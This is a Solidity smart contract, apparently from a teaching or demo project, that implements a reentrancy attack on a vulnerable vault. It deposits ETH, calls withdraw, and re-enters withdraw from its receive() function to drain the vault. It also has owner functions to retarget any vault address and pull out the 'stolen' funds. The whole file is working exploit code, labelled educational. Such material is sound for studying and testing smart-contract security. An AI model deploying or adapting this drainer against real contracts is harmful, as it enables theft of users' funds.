// SPDX-License-Identifier: MIT
pragma solidity ^0.8.22;

/**
 * @title IVault
 * @notice Interface for the vulnerable vault
 */
interface IVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function balances(address) external view returns (uint256);
}

/**
 * @title ReentrancyAttacker
 * @notice Contract that exploits reentrancy vulnerability in VulnerableVault
 * @dev For educational/demo purposes only
 * 
 * ATTACK FLOW:
 * 1. Attacker deposits small amount into vault
 * 2. Attacker calls attack() which calls vault.withdraw()
 * 3. Vault sends ETH to this contract
 * 4. receive() function catches the ETH and re-calls withdraw()
 * 5. Vault hasn't updated balances yet, so withdraw succeeds again
 * 6. Repeat until vault is drained or max attacks reached
 */
contract ReentrancyAttacker {
    
    // ============ Storage ============
    
    /// @notice Target vault contract
    IVault public vault;
    
    /// @notice Owner of this attacker contract
    address public owner;
    
    /// @notice Amount used per attack iteration
    uint256 public attackAmount;
    
    /// @notice Counter for reentrancy iterations
    uint256 public attackCount;
    
    /// @notice Maximum number of reentrancy loops (prevent infinite loop)
    uint256 public maxAttacks;
    
    /// @notice Track if attack is in progress
    bool public attacking;

    // ============ Events ============
    
    /// @notice Emitted on each reentrancy iteration
    event ReentrancyTriggered(uint256 iteration, uint256 balanceAtIteration);
    
    /// @notice Emitted when attack completes
    event AttackComplete(uint256 totalIterations, uint256 totalStolen);
    
    /// @notice Emitted when funds are withdrawn by owner
    event FundsWithdrawn(address indexed to, uint256 amount);

    // ============ Modifiers ============
    
    modifier onlyOwner() {
        require(msg.sender == owner, "Not owner");
        _;
    }

    // ============ Constructor ============
    
    /**
     * @notice Deploy attacker targeting a specific vault
     * @param _vault Address of the vulnerable vault
     */
    constructor(address _vault) {
        vault = IVault(_vault);
        owner = msg.sender;
        maxAttacks = 10; // Default max iterations
    }

    // ============ Attack Functions ============
    
    /**
     * @notice Execute the reentrancy attack
     * @dev Deposits msg.value then withdraws recursively
     */
    function attack() external payable onlyOwner {
        require(msg.value > 0, "Need ETH to attack");
        require(!attacking, "Attack in progress");
        
        attackAmount = msg.value;
        attackCount = 0;
        attacking = true;
        
        // Step 1: Deposit into vault (establishes legitimate balance)
        vault.deposit{value: msg.value}();
        
        // Step 2: Withdraw - this triggers the reentrancy
        vault.withdraw(msg.value);
        
        attacking = false;
        
        emit AttackComplete(attackCount, address(this).balance);
    }

    /**
     * @notice Receive ETH - this is where reentrancy happens
     * @dev Called by vault during withdraw, re-enters to drain more
     */
    receive() external payable {
        if (attacking && attackCount < maxAttacks) {
            uint256 vaultBalance = address(vault).balance;
            
            // Only continue if vault has enough funds
            if (vaultBalance >= attackAmount) {
                attackCount++;
                emit ReentrancyTriggered(attackCount, vaultBalance);
                
                // RE-ENTER: Call withdraw again before state is updated
                // Use try-catch to gracefully handle when vault runs out
                try vault.withdraw(attackAmount) {
                    // Success - reentrancy continues
                } catch {
                    // Vault ran out or was paused - stop attacking
                    attacking = false;
                }
            }
        }
    }

    // ============ Configuration ============
    
    /**
     * @notice Set maximum attack iterations
     * @param _maxAttacks New max (prevents infinite loops/gas exhaustion)
     */
    function setMaxAttacks(uint256 _maxAttacks) external onlyOwner {
        maxAttacks = _maxAttacks;
    }
    
    /**
     * @notice Update target vault
     * @param _vault New vault address
     */
    function setVault(address _vault) external onlyOwner {
        vault = IVault(_vault);
    }

    // ============ Withdraw Stolen Funds ============
    
    /**
     * @notice Withdraw all ETH from this contract
     */
    function withdrawFunds() external onlyOwner {
        uint256 balance = address(this).balance;
        require(balance > 0, "No funds");
        
        (bool success, ) = owner.call{value: balance}("");
        require(success, "Withdraw failed");
        
        emit FundsWithdrawn(owner, balance);
    }
    
    /**
     * @notice Get contract ETH balance
     */
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
